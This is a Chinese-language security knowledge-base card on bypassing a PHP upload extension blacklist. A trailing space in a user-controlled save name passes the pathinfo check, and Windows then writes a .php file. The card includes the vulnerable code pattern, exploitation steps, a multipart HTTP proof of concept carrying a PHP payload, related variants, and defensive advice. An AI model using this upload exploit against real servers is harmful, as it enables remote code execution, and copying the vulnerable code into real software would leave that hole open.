---
id: web-generic-file-upload-save-name-pathinfo-trailing-space
title: save_name 保存名可控 + pathinfo 后缀黑名单：文件名尾空格使扩展名不匹配，Windows 落盘去空格还原 .php
type: scenario
domain: web
path: web/generic/file-upload
technique: save-name-pathinfo-trailing-space
tags:
- web
- file-upload
- php
- blacklist
- bypass
- trailing-space
- windows
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1249
  verified_at: '2026-12-14T12:44:48+08:00'
  notes: 已对照原文核对：save_name 完全可控 + pathinfo 取后缀黑名单精确比较，尾空格使扩展名为 php+空格 通过校验，Windows 落盘去尾空格还原 .php；截图确认响应回显 img src 带尾空格、经 include 执行 phpinfo 成功；卡内已注明原文 0x2b→0x00 截断变体未打通；原文未标注受影响版本，affected_versions 留空。
url: /docs/web/generic/file-upload/web-generic-file-upload-save-name-pathinfo-trailing-space/
draft: false
kb_aliases:
- save_name 尾空格
- pathinfo 扩展名黑名单绕过
- 上传保存名可控
- Windows 文件名尾空格
- 上传文件名末尾空格
---

## 一句话结论

上传接口把用户 POST 的 `save_name` 直接拼进保存路径、再用 `pathinfo(..., PATHINFO_EXTENSION)` 取后缀与黑名单做精确比较时，在 `save_name` 末尾加一个空格会得到扩展名 `"php "`（不在黑名单中）从而通过校验；`move_uploaded_file()` 在 Windows 上落盘时文件系统自动去掉文件名尾部空格，实际生成 `upload-19.php`，按 PHP 解析执行。

## 原理

- **保存路径全由用户字段决定**：典型代码为
  ```php
  $file_name = $_POST['save_name'];
  $file_ext = pathinfo($file_name, PATHINFO_EXTENSION);
  if (!in_array($file_ext, $deny_ext)) {
      $img_path = UPLOAD_PATH . '/' . $file_name;
      move_uploaded_file($_FILES['upload_file']['tmp_name'], $img_path);
  }
  ```
  服务端没有重新生成文件名或后缀，校验值与落盘值来自同一字段。
- **pathinfo 不 trim**：`pathinfo('upload-19.php ', PATHINFO_EXTENSION)` 返回 `'php '`（带尾空格），黑名单数组里的 `'php'` 与之做 `in_array` 精确比较不相等，校验通过。
- **Windows 落盘规范化**：Win32 文件 API 会去掉路径组件末尾的空格和点，`move_uploaded_file()` 写 `upload-19.php ` 时实际创建 `upload-19.php`，于是“校验看到的名字”与“磁盘上的名字”不一致。
- **执行**：落盘文件位于 Web 可访问目录，直接访问或经文件包含（图片马场景）即可执行；响应 HTML 中仍回显带空格的 `img src="../upload/upload-19.php "`，可据此确认落盘名。
- **平台边界**：Linux 文件系统保留尾部空格，该变体失效（文件名字面为 `upload-19.php `，按 `.php` 访问不到）。

## 触发条件

- PHP 运行在 Windows 主机上。
- `save_name`（或等价的“保存文件名/完整保存路径”参数）完全用户可控，且校验与落盘使用同一字段。
- 后缀校验为精确匹配黑名单且比较前未 `trim`/规范化。
- 上传目录位于 Web 根内并允许 PHP 解析。

## 利用步骤

1. 抓上传包，确认存在 `save_name` 之类的保存名字段及后缀黑名单提示。
2. `save_name` 填 `upload-19.php `（末尾一个空格），上传文件用图片马或一句话（原文用带 JFIF 头的图片马内容）。
3. 发送后在响应中看到 `img src="../upload/upload-19.php "`，说明校验通过且按带空格的名字拼路径。
4. 访问 `http://target/upload/upload-19.php` 或经文件包含点包含它，确认代码执行。

## PoC

```http
POST /upload.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="upload_file"; filename="78.jpg"
Content-Type: image/jpeg

<真实图片头 + <?php phpinfo(); ?>>
------X
Content-Disposition: form-data; name="save_name"

upload-19.php 
------X
Content-Disposition: form-data; name="submit"

submit
------X--
```

`save_name` 的值 `upload-19.php ` 末尾必须保留空格；部分客户端会裁剪表单值，用代理原始报文或十六进制视图发送。原文另有把 `+`（`0x2b`）改为 `0x00` 的截断变体，因发包失败未验证，空字节截断本身见 [[web-generic-file-upload-null-byte-path-truncation]]。

## 变体与关联

- **尾点/`::$DATA`**：`upload-19.php.`（pathinfo 扩展名为空）或 NTFS 备用数据流 `upload-19.php::$DATA` 同样可使精确匹配黑名单失配，Windows 落盘还原为 `.php`，与尾空格同属“校验名 ≠ 落盘名”。
- **空字节截断**：`save_name` 中注入 NUL 截掉服务端追加内容，条件为 PHP < 5.3.4 且 `magic_quotes_gpc=Off`，见 [[web-generic-file-upload-null-byte-path-truncation]]。
- **Java 同类卡**：[[web-generic-file-upload-extension-blacklist-trailing-space]]（Servlet 取 `ext="jsp "` 精确 equals 失配，Windows 落成 `.jsp`）；本卡是 PHP `pathinfo` + 完整保存名可控的变体。
- **路径穿越**：`save_name` 为完整相对路径，代码层面还可 `../` 穿越到其他目录，原文未验证。

## 检测与防御

- 检测：multipart 表单值中出现尾随空格/点/`::$DATA` 的保存名；上传目录出现 `.php` 等脚本文件且响应回显名与实际名不一致。
- 防御：扩展名白名单并在比较前统一 `trim()`、转小写、去除尾部点/空格；不信任用户提供的完整保存路径，服务端固定生成文件名与后缀；上传目录移出 Web 根或禁止脚本解析。
